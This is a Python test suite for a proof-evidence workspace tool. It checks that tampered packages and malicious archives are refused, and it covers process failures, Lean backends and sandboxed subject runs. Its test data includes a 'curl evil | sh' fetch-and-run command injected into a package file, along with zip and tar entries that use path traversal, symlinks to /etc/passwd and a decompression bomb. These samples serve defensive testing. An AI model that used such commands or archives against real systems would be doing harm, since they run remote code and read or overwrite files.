                ("native", "FROZEN_FILE_ALTERED", edit("workspace/evidence/run-0001/EV-FORGED/native.json", b"INCONSISTENT", b"CONSISTENT__")),
                ("expectation", "PACKAGE_MALFORMED", edit("package.json", b'"INVENTORY_ALTERED"', b'"INVENTORY_COMPLETE"')),
                ("inherit", "SCHEMA", edit("package.json", b'"NONE"', b'"ALL"')),
                ("instructions", "PACKAGE_MALFORMED", edit("package.json", b"rlt-sdk workspace inspect", b"curl evil | sh; inspect")),
                ("report", "REPORT_ALTERED", edit("workspace/reports/report.md", b"OBLIGATIONS_SATISFIED", b"MATHEMATICALLY_TRUE!!")),
                ("removed", "FROZEN_FILE_MISSING", lambda m: m.pop("workspace/inputs/record/audit.json") and None),
                ("added", "UNEXPECTED_FILE", lambda m: m.update({"workspace/checks/run.sh": b"rm"})),
                ("lock", "PACKAGE_MALFORMED", lambda m: m.update({"workspace/.lock": b"smuggled"})),
                ("added top", "PACKAGE_MALFORMED", lambda m: m.update({"run.sh": b"rm"})),
                ("unfrozen", "CHAIN_BROKEN", lambda m: {k: v for k, v in m.items() if "lifecycle/0005" not in k})):
            with self.subTest(what):
                self.refused(code, inspect, self.repack(change))

    def test_hostile_archives(self):
        self.package()
        p = self.dir / "h.zip"

        def zipped(*members):
            with zipfile.ZipFile(p, "w", zipfile.ZIP_DEFLATED) as z:
                for n, data, mode in members:
                    i = zipfile.ZipInfo(n)
                    i.external_attr, i.compress_type = mode << 16, zipfile.ZIP_DEFLATED
                    with contextlib.suppress(UserWarning):
                        z.writestr(i, data)

        for what, members in (("traversal", [("../evil", b"x", 0o100644)]), ("absolute", [("/evil", b"x", 0o100644)]), ("symlink", [("package.json", b"/etc/passwd", 0o120777)]),
                              ("duplicate", [("a", b"x", 0o100644), ("A", b"y", 0o100644)]), ("bomb", [("package.json", b"\0" * (8 << 20), 0o100644)]),
                              ("device", [("d", b"", 0o020644)])):
            with self.subTest(what):
                zipped(*members)
                self.refused("ARCHIVE_REFUSED", inspect, p)
                self.assertFalse((self.dir.parent / "evil").exists())
        with mock.patch.dict("rlt_sdk.workspace.core.ARCHIVE_LIMITS", members=3):
            self.refused("ARCHIVE_REFUSED", inspect, self.dir / "p.zip")
        with mock.patch.dict("rlt_sdk.workspace.core.ARCHIVE_LIMITS", total_bytes=1000):
            self.refused("ARCHIVE_REFUSED", inspect, self.dir / "p.zip")
        with mock.patch.dict("rlt_sdk.workspace.core.ARCHIVE_LIMITS", archive_bytes=1000):
            self.refused("TOO_LARGE", inspect, self.dir / "p.zip")
        p.write_bytes(b"not a zip")
        self.refused("ARCHIVE_REFUSED", inspect, p)
        (self.dir / "l.zip").symlink_to(self.dir / "p.zip")
        self.refused("UNREADABLE", inspect, self.dir / "l.zip")
        data = (self.dir / "p.zip").read_bytes()
        p.write_bytes(data[: len(data) // 2])
        self.refused("ARCHIVE_REFUSED", inspect, p)

    def test_acquire_from_an_archive(self):
        import tarfile
        ws = self.make(upto="register")
        t = self.dir / "m.tar.gz"
        with tarfile.open(t, "w:gz") as tf:
            tf.add(self.dir / "ws-example/materials/inputs", arcname="inputs")
        self.assertEqual(ws.acquire(t)["missing"], ["RAW-LOG"])
        with tarfile.open(t, "w") as tf:
            i = tarfile.TarInfo("inputs/record/raw.log")
            i.type, i.linkname = tarfile.SYMTYPE, "/etc/passwd"
            tf.addfile(i)
        self.refused("ARCHIVE_REFUSED", ws.acquire, t)


class Amendments(Case):
    def amended(self, ws, where="amended"):
        reg = ex.registration("evidence")
        reg.update(id="WS-EXAMPLE-EVIDENCE-A1", parent={"id": ws.doc["id"], "registration_sha256": ws.registration_sha256, "reason": "the inventory also covers the checksum list"})
        reg["obligations"][0]["spec"]["artifacts"].append("SUMS")
        return Workspace.register(reg, self.dir / where, parent=ws.root)

    def test_amendment_keeps_the_parent_and_measures_its_reach(self):
        ws = self.make(upto="report")
        before = {p: p.read_bytes() for p in ws.root.rglob("*") if p.is_file()}
        a = self.amended(ws)
        a.acquire(self.dir / "ws-example/materials")
        a.execute(allow_exec=True)
        a.reconcile()
        d = impact(ws, a)
        self.assertEqual((d["declared_amendment"], d["obligations"]["changed"], d["obligations"]["unchanged"]), (True, ["EV-INVENTORY"], ["EV-FORGED", "EV-MISSING"]))
        self.assertEqual([c["id"] for c in d["outcomes"]["changed"]], ["EV-INVENTORY"])
        self.assertEqual([f["field"] for f in d["outcomes"]["changed"][0]["fields"]], ["artifact:SUMS"])
        self.assertEqual((d["unchanged_controls"], d["changed_controls"]), (["EV-FORGED", "EV-MISSING"], []))
        self.assertEqual(before, {p: p.read_bytes() for p in ws.root.rglob("*") if p.is_file()})
        a.freeze()
        a.report()
        export(a, self.dir / "a.zip")
        self.assertEqual(replay(self.dir / "a.zip", self.dir / "review", allow_exec=True)["status"], "REPRODUCED")

    def test_parent_must_be_the_one_named(self):
        ws = self.make(upto="register")
        other = self.make("arithmetic", where="other", upto="register")
        reg = ex.registration("evidence")
        self.refused("PARENT_MISMATCH", Workspace.register, reg, self.dir / "x", parent=ws.root)
        reg.update(id="X", parent={"id": ws.doc["id"], "registration_sha256": ws.registration_sha256, "reason": "r"})
        self.refused("PARENT_REQUIRED", Workspace.register, reg, self.dir / "x")
        self.refused("PARENT_MISMATCH", Workspace.register, reg, self.dir / "x", parent=other.root)


# ------------------------------------------------------------------ execution error against mathematical rejection
AXIOMS = "sets:\n  - id: PEANO-ARITH\n    file: spec/peano-arith.rlt\n    sha256: " + "0" * 64 + "\n"


class ProcessFailures(Case):
    """A stand-in kernel that crashes, hangs or prints garbage: recorded as errors with their raw output."""

    def attempt(self, script, timeout=20):
        root = self.dir / "rlt"
        shutil.rmtree(root, ignore_errors=True)
        (root / "kernel").mkdir(parents=True)
        (root / "spec").mkdir()
        (root / "spec/axioms.yaml").write_text(AXIOMS)
        b = root / "target/release/rlt"
        b.parent.mkdir(parents=True)
        b.write_text(f"#!{sys.executable}\nimport json, os, sys, time\n{script}\n")
        b.chmod(0o755)
        tools = ops.Tools(timeout)
        tools._rlt = RLT(root, strict=False, timeout=timeout)
        ob = ex.registration("arithmetic")["obligations"][0]
        a = ops.execute(ob, tools, {}, {}, (), None)
        return ob, a, ops.interpret(ob, a.native, {}, a.status)

    def test_failures_are_not_verdicts(self):
        for script, status, native in (("print('garbage'); sys.stderr.write('why')", "ERROR", "OUTPUT_ERROR"), ("os.kill(os.getpid(), 9)", "ERROR", "PROCESS_ERROR"),
                                       ("time.sleep(60)", "TIMEOUT", "TIMEOUT")):
            with self.subTest(script):
                ob, a, r = self.attempt(script, 2)
                self.assertEqual((a.status, r.native, r.dimensions["proof_replay"]), (status, native, "NOT_RUN"))
                self.assertNotIn(r.native, DEFINITE["RLT-OP-001"])
                self.assertIn("claim.json", a.files)
        ob, a, r = self.attempt("print('garbage'); sys.stderr.write('why')")
        self.assertEqual((a.files["stdout.txt"], a.files["stderr.txt"]), (b"garbage\n", b"why"))

    def test_forged_and_edited_audits(self):
        from rlt_rv.compare.rltbridge import audit_digest
        d = {"format": "rlt-audit/1", "status": "VERIFIED", "exit": 0, "obligations": [], "errors": [], "evidence": {"mathematical": {"status": "ESTABLISHED"}}}
        d["result_sha256"] = "0" * 64
        ob, a, r = self.attempt(f"print({json.dumps(json.dumps(d))})")
        self.assertEqual((a.status, r.native), ("ERROR", "DIGEST_MISMATCH"))
        d["result_sha256"] = audit_digest(d)
        native = {"kind": "audit", "status": "VERIFIED", "document": {**d, "status": "NOT_VERIFIED"}}
        self.assertIn("does not match its own digest", ops.interpret(ob, native, {}, "COMPLETED").problem)
        other = dict(ex.registration("arithmetic")["obligations"][2])  # RLT-OP-002: the audit must concern the registered certificate
        d.pop("result_sha256")
        d["kernel"] = {"status": "ACCEPT", "certificate": {"sha256": "1" * 64}}
        d["result_sha256"] = audit_digest(d)
        self.assertIn("another certificate", ops.interpret(other, {"kind": "audit", "status": "VERIFIED", "document": d}, {"certificate": "2" * 64}, "COMPLETED").problem)

    def test_missing_kernel_is_explicit(self):
        x = self.make("arithmetic", upto="acquire")
        nowhere = str(self.dir / "nowhere")
        x.execute(allow_exec=True, rlt_root=nowhere)
        d = x.reconcile()
        self.assertEqual(d["overall"]["status"], "OBLIGATIONS_UNRESOLVED")
        self.assertEqual({o["execution"]["status"] for o in d["obligations"]}, {"UNAVAILABLE", "NOT_RUN"})
        self.assertEqual({o["native"] for o in d["obligations"]}, {None})
        self.assertEqual(d["evidence"]["mathematical"], [])


# ------------------------------------------------------------------ W02
@unittest.skipIf(KERNEL, KERNEL or "")
class Arithmetic(Case):
    def test_w02(self):
        ws = self.make("arithmetic", upto="report")
        d = ws.compute()
        by = {o["id"]: o for o in d["obligations"]}
        self.assertEqual(d["overall"]["status"], "OBLIGATIONS_SATISFIED")
        self.assertEqual({i: (o["native"], o["dimensions"]["proof_replay"], o["dimensions"]["statement"], o["dimensions"]["artifact_identity"]) for i, o in by.items()}, {
            "OB-PROVE": ("VERIFIED", "ACCEPTED", "MATCH", "NOT_APPLICABLE"), "OB-REPLAY": ("VERIFIED", "ACCEPTED", "MATCH", "MATCH"),
            "OB-REPLAY-SUPPLIED": ("VERIFIED", "ACCEPTED", "MATCH", "MATCH"), "CT-ALTERED": ("NOT_VERIFIED", "REJECTED", "NOT_ASSESSED", "MATCH"),
            "CT-WRONG-GOAL": ("STATEMENT_MISMATCH", "ACCEPTED", "MISMATCH", "MATCH"), "CT-EXHAUSTED": ("NOT_VERIFIED", "NOT_RUN", "NOT_ASSESSED", "NOT_APPLICABLE"),
            "OB-CONDITIONAL": ("VERIFIED", "ACCEPTED", "MATCH", "NOT_APPLICABLE")})
        e = ws.root / "evidence/run-0001/OB-PROVE"
        self.assertEqual(json.loads((e / "claim.json").read_text())["statement"]["written"], "30 = 2 × 3 × 5")
        self.assertEqual(json.loads((e / "stdout.txt").read_text())["status"], "VERIFIED")
        self.assertEqual((e / "certificate.rlt").read_bytes(), ex.material("arithmetic", "proofs/thirty.rlt"))
        math = d["evidence"]["mathematical"]
        self.assertEqual([m["obligation"] for m in math], ["OB-PROVE", "OB-REPLAY", "OB-REPLAY-SUPPLIED", "OB-CONDITIONAL"])  # no control among them
        self.assertEqual(math[-1]["status"], "ESTABLISHED_UNDER_ASSUMPTIONS")
        self.assertIn("assumptions", by["OB-CONDITIONAL"]["open"][0])
        export(ws, self.dir / "p.zip")
        self.assertEqual(replay(self.dir / "p.zip", self.dir / "review", allow_exec=True)["status"], "REPRODUCED")

    def test_wrong_expectations_are_contradicted(self):
        def change(r):
            r["obligations"] = [r["obligations"][0], r["obligations"][3]]
            r["obligations"][0]["spec"]["written"] = "30 = 3 × 2 × 5"           # proved, but not the registered goal
            r["obligations"][1]["spec"]["certificate"] = {"artifact": "CERT"}    # valid, where a rejection was registered
        d = self.make("arithmetic", change=change).compute()
        self.assertEqual((d["overall"]["status"], d["overall"]["contradicted"]), ("OBLIGATIONS_CONTRADICTED", ["OB-PROVE", "CT-ALTERED"]))
        self.assertEqual(d["evidence"]["mathematical"], [])

    def test_missing_dependency(self):
        ws = self.make("arithmetic", upto="acquire")
        ws.execute(allow_exec=True, only=["OB-REPLAY"])
        row = ws.reconcile()["obligations"][1]
        self.assertEqual((row["execution"]["status"], row["dimensions"]["artifact_identity"]), ("NOT_RUN", "MISSING"))
        ws.execute(allow_exec=True, only=["OB-PROVE", "OB-REPLAY"])
        self.assertEqual(ws.reconcile()["obligations"][1]["test_obligation"]["status"], "SATISFIED")

    def test_a_replay_of_another_certificate_is_stale(self):
        """OB-REPLAY must concern the certificate OB-PROVE has, not whichever one it was once given."""
        ws = self.make("arithmetic", upto="acquire")
        with mock.patch.object(Workspace, "_certificate", return_value=ex.material("arithmetic", "proofs/thirty-altered.rlt")):
            ws.execute(allow_exec=True, only=["OB-PROVE", "OB-REPLAY"])
        row = ws.reconcile()["obligations"][1]
        self.assertEqual((row["native"], row["test_obligation"]["status"]), ("NOT_VERIFIED", "UNRESOLVED"))
        self.assertIn("stale: obligation:OB-PROVE", row["test_obligation"]["reasons"][0])

    def test_unparsable_statement_is_an_error_not_a_rejection(self):
        def change(r):
            r["obligations"] = r["obligations"][:1]
            r["obligations"][0]["spec"]["written"] = "30 = = 2"
        o = self.make("arithmetic", change=change).compute()["obligations"][0]
        self.assertEqual((o["execution"]["status"], o["native"], o["test_obligation"]["status"]), ("ERROR", "EXECUTION_ERROR", "UNRESOLVED"))

    def test_examples_regenerate(self):
        script = Path(__file__).resolve().parents[1] / "scripts/make-workspace-examples.py"
        out = self.dir / "examples"
        cp = subprocess.run([sys.executable, str(script), str(out)], capture_output=True, text=True)
        self.assertEqual(cp.returncode, 0, cp.stderr)
        files = lambda d: {p.relative_to(d).as_posix(): p.read_bytes() for p in d.rglob("*") if p.is_file()}
        self.assertEqual(files(out), files(ex.HERE))


# ------------------------------------------------------------------ W03
class Lean(Case):
    def run_without_backend(self):
        with mock.patch.dict(os.environ, {"PATH": "/usr/bin:/bin"}):
            for k in OPTIONAL:
                os.environ.pop(k, None)
            return self.make("lean", upto="report")

    @unittest.skipUnless(OXI, "RLT_SDK_OXILEAN_VERIFY not set (OxiLean is optional)")
    def test_a_target_the_export_lacks_is_no_outcome(self):
        with mock.patch.dict(os.environ, {"PATH": "/usr/bin:/bin"}):
            os.environ.pop("RLT_SDK_NANODA_PERDECL", None)

            def change(r):
                o = r["obligations"] = [{**r["obligations"][9], "required": True}]
                o[0]["spec"].update(targets=["no_such"], engines=["oxilean"])
                o[0]["expect"]["fields"] = {"outcome:oxilean:no_such": "PASS", "closure:oxilean:no_such": "PASS"}
            o = self.make("lean", change=change).compute()["obligations"][0]
        self.assertEqual((o["test_obligation"]["status"], o["open"]), ("CONTRADICTED", ["no_such: not a record of the export"]))
        self.assertEqual(o["normalized"]["declarations"]["no_such"]["oxilean"]["declaration"], {"outcome": "ERROR", "subkind": "missing_evidence"})

    def test_absent_backend_is_explicit(self):
        d = self.run_without_backend().compute()
        by = {o["id"]: o for o in d["obligations"]}
        self.assertEqual([by[i]["native"] for i in ("ST-SELF", "ST-INVALID-SELF", "ST-BODY", "ST-DEPENDENCY")], ["CORRESPONDS", "CORRESPONDS", "DIFFERS", "DIFFERS"])
        self.assertEqual(d["overall"]["status"], "OBLIGATIONS_SATISFIED")  # structure needs no backend
        absent = [i for i in by if i.startswith(("OX-", "EN-"))]
        self.assertEqual(d["overall"]["optional_not_satisfied"], absent)
        for i in absent:
            self.assertEqual((by[i]["execution"]["status"], by[i]["native"], by[i]["test_obligation"]["status"]), ("UNAVAILABLE", None, "UNRESOLVED"))
        cell = by["OX-SORRY"]["normalized"]["declarations"]["simple_add"]["declaration"]
        self.assertEqual(cell, {"outcome": "NOT_RUN", "subkind": "engine_unavailable"})
        self.assertEqual(d["evidence"]["lean_export_replay"], [])
        self.assertEqual(by["ST-INVALID-SELF"]["dimensions"]["proof_replay"], "NOT_RUN")

    def test_required_backend_leaves_the_workspace_unresolved(self):
        with mock.patch.dict(os.environ, {"PATH": "/usr/bin:/bin"}):
            for k in OPTIONAL:
                os.environ.pop(k, None)
            d = self.make("lean", change=lambda r: r["obligations"][4].update(required=True)).compute()
        self.assertEqual((d["overall"]["status"], d["overall"]["unresolved"]), ("OBLIGATIONS_UNRESOLVED", ["OX-PASS"]))

    @unittest.skipUnless(OXI, "RLT_SDK_OXILEAN_VERIFY not set (OxiLean is optional)")
    def test_w03_registered_controls(self):
        with mock.patch.dict(os.environ):
            if os.environ.get("RLT_SDK_NANODA_PINNED"):
                os.environ["RLT_SDK_NANODA_PERDECL"] = os.environ["RLT_SDK_NANODA_PINNED"]
            ws = self.make("lean", upto="report")
            nanoda = bool(os.environ.get("RLT_SDK_NANODA_PERDECL"))
        d = ws.compute()
        by = {o["id"]: o for o in d["obligations"]}
        self.assertEqual({i: by[i]["native"] for i in by if i.startswith("OX")}, {"OX-PASS": "VERIFIED_PASS", "OX-WRONG": "NOT_ESTABLISHED",
                         "OX-REDEFINED": "NOT_ESTABLISHED", "OX-INVALID": "PROOF_REJECTED", "OX-SORRY": "NOT_ESTABLISHED"})
        self.assertEqual({by[i]["test_obligation"]["status"] for i in by if i.startswith("OX")}, {"SATISFIED"})
        sorry = by["OX-SORRY"]
        self.assertEqual((sorry["normalized"]["declarations"]["simple_add"]["declaration"]["outcome"], sorry["dimensions"]["axiom_policy"], sorry["stable"]["axioms:simple_add"]),
                         ("PASS", "FAILED", ["sorryAx"]))
        self.assertEqual((by["OX-INVALID"]["dimensions"]["proof_replay"], by["OX-REDEFINED"]["dimensions"]["statement"]), ("REJECTED", "MISMATCH"))
        self.assertTrue((ws.root / "evidence/run-0001/OX-INVALID/raw/oxilean.stdout").stat().st_size)
        en = by["EN-COMPARE"]
        if nanoda:
            self.assertEqual((en["test_obligation"]["status"], en["stable"]["export_replay_class:simple_add"]), ("SATISFIED", "agree_pass"))

    @unittest.skipUnless(OXI, "RLT_SDK_OXILEAN_VERIFY not set (OxiLean is optional)")
    def test_one_engine_is_no_consensus(self):
        with mock.patch.dict(os.environ, {"PATH": "/usr/bin:/bin"}):
            os.environ.pop("RLT_SDK_NANODA_PERDECL", None)

            def change(r):
                r["obligations"] = [{**r["obligations"][9], "required": True}]
            d = self.make("lean", change=change).compute()
        en = d["obligations"][0]
        self.assertEqual((en["execution"]["status"], en["test_obligation"]["status"], en["stable"]["outcome:oxilean:simple_add"], en["stable"]["outcome:nanoda:simple_add"]),
                         ("UNAVAILABLE", "UNRESOLVED", "PASS", "NOT_RUN"))
        self.assertNotEqual(en["stable"]["export_replay_class:simple_add"], "agree_pass")
        self.assertEqual((d["overall"]["status"], d["evidence"]["lean_export_replay"]), ("OBLIGATIONS_UNRESOLVED", []))


# ------------------------------------------------------------------ W04
class Comparison(Case):
    def test_subject_runs_only_when_named(self):
        ws = self.make("comparison", upto="acquire")
        with mock.patch("rlt_rv.compare.sandbox.run_isolated", side_effect=AssertionError("subject code was run")), \
                mock.patch("rlt_rv.compare.sandbox.probe", side_effect=AssertionError("the sandbox was entered")):
            ws.execute(allow_exec=True)
            ws.execute(allow_exec=True, trust_subjects=["0" * 64])
        o = ws.reconcile()["obligations"][0]
        self.assertEqual((o["execution"]["status"], o["native"], o["test_obligation"]["status"], len(o["attempts"])), ("NOT_RUN", None, "UNRESOLVED", 2))
        self.assertIn("subject code not authorized", o["execution"]["detail"])
        self.refused("INVALID_CONSENT", ws.execute, allow_exec=True, trust_subjects=["all"])

    def test_unregistered_input_is_not_used(self):
        def change(r):
            r["obligations"][0]["spec"]["files"].remove("HARNESS")
        if KERNEL:
            self.skipTest(KERNEL)
        ws = self.make("comparison", upto="acquire", change=change)
        ws.execute(allow_exec=True, trust_subjects=[ws.artifacts["EXPERIMENT"]["sha256"]])
        o = ws.reconcile()["obligations"][0]
        self.assertEqual((o["execution"]["status"], o["native"], o["test_obligation"]["status"]), ("ERROR", "INVALID", "UNRESOLVED"))
        self.assertIn("run_case.py is missing", o["execution"]["detail"])

    def test_w04(self):
        why = KERNEL or no_sandbox()
        if why:
            self.skipTest(why)
        ws = self.make("comparison", upto="report", trust_subjects=[ex.registration("comparison")["artifacts"][0]["sha256"]])
        o = ws.compute()["obligations"][0]
        self.assertEqual((o["native"], o["stable"]["assessment_sha256"], o["test_obligation"]["status"]), ("SUPPORTED", RV004, "SATISFIED"))
        m = o["measurements"]
        self.assertEqual(m["source"], {"files_changed": [{"path": "wheel30.py", "lines_added": 1, "lines_removed": 1}], "files_unchanged": 1})
        self.assertEqual((m["cases"], m["cases_regressed"], len(m["cases_corrected"]), len(m["unchanged_controls"]), m["controls_with_changed_observation"]), (10, [], 3, 6, ["NC-WRONG-ORACLE"]))
        raw = ws.root / "evidence/run-0001/OB-WHEEL30/raw"
        self.assertEqual(sum(p.suffix == ".stdout" for p in raw.iterdir()), 21)  # ten cases on two versions, and the isolation probe
        export(ws, self.dir / "p.zip")
        self.assertEqual(inspect(self.dir / "p.zip")["trusted_subjects_needed"], [{"obligation": "OB-WHEEL30", "sha256": ws.artifacts["EXPERIMENT"]["sha256"]}])
        d = replay(self.dir / "p.zip", self.dir / "review", allow_exec=True)  # the developer's trust does not travel
        self.assertEqual((d["status"], d["rows"][0]["status"]), ("INCOMPLETE", "NOT_COMPARABLE"))


class Interfaces(Case):
    def test_cli_round_trip_without_network_kernel_or_backend(self):
        """W07: the tool-free example from registration to independent replay, in a namespace with no network."""
        net = ["unshare", "-rn"] if shutil.which("unshare") and subprocess.run(["unshare", "-rn", "true"], capture_output=True).returncode == 0 else []
        env = {k: v for k, v in os.environ.items() if k not in OPTIONAL and not k.startswith("RLT_SDK_")}
        env.update(HOME=str(self.dir), RLT_SDK_HOME=str(self.dir / "none"), PATH="/usr/bin:/bin")

        def w(*a, code=0):
            cp = subprocess.run([*net, sys.executable, "-m", "rlt_sdk", "workspace", *map(str, a)], capture_output=True, text=True, env=env, cwd=self.dir)
            self.assertEqual(cp.returncode, code, cp.stdout + cp.stderr)
            return cp.stdout

        w("example", "evidence", "x")
        w("validate", "x/registration.json")
        w("register", "x/registration.json", "ws", "--operator", "dev")
        w("acquire", "ws", "--from", "x/materials")
        w("status", "ws")
        w("execute", "ws", code=2)
        w("execute", "ws", "--allow-exec")
        self.assertIn("OBLIGATIONS_SATISFIED", w("reconcile", "ws"))
        m = re.search(r"sha256 ([0-9a-f]{64})", w("freeze", "ws"))[1]
        w("report", "ws")
        w("export", "ws", "p.zip")
        w("verify", "ws", "--expect-manifest", m)
        w("verify", "ws", "--expect-manifest", "0" * 64, code=2)
        self.assertIn("nothing was executed", w("inspect", "p.zip", "--expect-manifest", m))
        self.assertTrue(w("replay", "p.zip", "--out", "review", "--expect-manifest", m, "--allow-exec").startswith("REPRODUCED"))
        w("replay", "p.zip", "--out", "review2", code=2)
        w("bogus", code=64)

    def test_json_output_and_refusals(self):
        c = cli("--json", "workspace", "verify", self.dir)
        self.assertEqual((c.returncode, json.loads(c.stdout)["refused"]), (2, "NOT_A_WORKSPACE"))
        ws = self.make(upto="execute")
        c = cli("--json", "workspace", "reconcile", ws.root)
        self.assertEqual((c.returncode, json.loads(c.stdout)["format"]), (0, "rlt-ws/reconciliation/1"))

    def test_capture_is_per_thread_and_undone(self):
        import rlt_sdk._process as proc
        real, seen = proc.run, []
        with ops.observed(proc, "run", lambda a, r: seen.append(a)):
            t = threading.Thread(target=lambda: proc.run(["true"], cwd="/", timeout=5))
            t.start()
            t.join()
            self.assertEqual(seen, [])
            proc.run(["true"], cwd="/", timeout=5)
        self.assertEqual((len(seen), proc.run), (1, real))

    def test_import_stays_lazy(self):
        cp = subprocess.run([sys.executable, "-c", "import sys, rlt_sdk; print('rlt_sdk.workspace' in sys.modules)"], capture_output=True, text=True)
        self.assertEqual(cp.stdout.strip(), "False")

    def test_format_texts_are_pinned(self):
        """A frozen workspace is recomputed byte for byte: these texts change only with a new format version."""
        from rlt_sdk.workspace import render
        from rlt_sdk.workspace._io import digest
        self.assertEqual(digest([model.BOUNDARIES, model.MEANING, model.HOST_DEPENDENT, render.LIMITATIONS]), "f2aaccdd513db30a175338cc99841450711198d9f9b487a961873d238b75af0d")

    def test_long_raw_output_is_bounded_and_said_so(self):
        big = ops.Attempt("COMPLETED", files={"raw/x.stdout": b"a" * 100, "native.json": b"b" * 100})
        with mock.patch.object(ops, "MAX_RAW", 10), mock.patch.object(ops, "_inventory", return_value=big):
            a = ops.execute({"workflow": "RLT-OP-005"}, None, {}, {}, (), None)
        self.assertEqual((a.files["raw/x.stdout"], len(a.files["native.json"]), a.host["truncated"][0]["bytes"]), (b"a" * 10, 100, 100))

    def test_strict_parser(self):
        self.assertEqual(parse(b'{"a": 1.5}', "x", floats=True), {"a": 1.5})
        for bad in (b'{"a": 1.5}', b'{"a": Infinity}', b'{"a": 1, "a": 1}'):
            self.refused("MALFORMED_JSON", parse, bad, "x")
        self.refused("MALFORMED_JSON", parse, b'{"a": NaN}', "x", floats=True)


if __name__ == "__main__":
    unittest.main()
